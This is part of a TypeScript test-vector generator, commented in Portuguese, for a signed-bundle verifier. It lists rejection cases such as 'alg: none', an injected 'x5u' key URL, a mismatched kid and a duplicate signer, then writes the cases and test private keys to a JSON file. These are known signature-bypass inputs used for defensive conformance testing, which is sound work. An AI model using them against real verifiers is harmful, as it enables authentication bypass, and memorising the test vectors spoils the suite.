add({ id: "not-canonical-order", rule: "BK-R11", description: "payload fora de ordem", bundle: await envelope(JSON.stringify({ version: 1, ...JSON.parse(p1) }), [CONTROL]), expect: { decision: "refuse", reason: "bundle.NOT_CANONICAL" } });
add({ id: "envelope-unprotected-header", rule: "BK-R11", description: "cabeçalho desprotegido no envelope", bundle: (await envelope(p1, [CONTROL])).replace('"signature":', '"header":{"kid":"x"},"signature":'), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "envelope-extra-member", rule: "BK-R17", description: "membro a mais no envelope", bundle: await envelope(p1, [CONTROL], { attachments: [] }), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "header-unknown-member", rule: "BK-R11", description: "membro desconhecido no cabeçalho protegido", bundle: await envelope(p1, [{ ...CONTROL, header: { x5u: "https://example.com/k" } }]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "header-alg-none", rule: "BK-R11", description: "alg diferente de ES256", bundle: await envelope(p1, [{ ...CONTROL, header: { alg: "none" } }]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "header-kid-mismatch", rule: "BK-R11", description: "kid que não é o thumbprint da jwk", bundle: await envelope(p1, [{ ...CONTROL, header: { kid: await kid(ROOT_KEY) } }]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "local-with-delegation", rule: "BK-R14", description: "assinatura local não leva delegação", bundle: await envelope(p1, [CONTROL, { ...LOCAL, dlg }]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });
add({ id: "duplicate-signer", rule: "BK-R14", description: "o mesmo kid duas vezes não conta como duas partes", bundle: await envelope(toMonitor, [CONTROL, CONTROL]), expect: { decision: "refuse", reason: "bundle.MALFORMED" } });

const out = {
  $comment: "Gerado por tools/contract/generate-sync.ts. Não edite à mão. Verify(bundle, state, floor, now) de spec/suite/control-plane-sync.md §5; org é a organização tirada do certificado do gate.",
  version: 1,
  now: NOW,
  org: ORG,
  floor,
  initialState: initial,
  keys: { root: pub(ROOT_KEY), controlPlane: pub(CP_KEY), local: pub(LOCAL_KEY), rootPrivate: ROOT_KEY, controlPlanePrivate: CP_KEY, localPrivate: LOCAL_KEY },
  delegation: dlg,
  cases,
};
writeFileSync(OUT, JSON.stringify(out, null, 2) + "\n");
console.log(`${cases.length} casos em ${OUT}`);
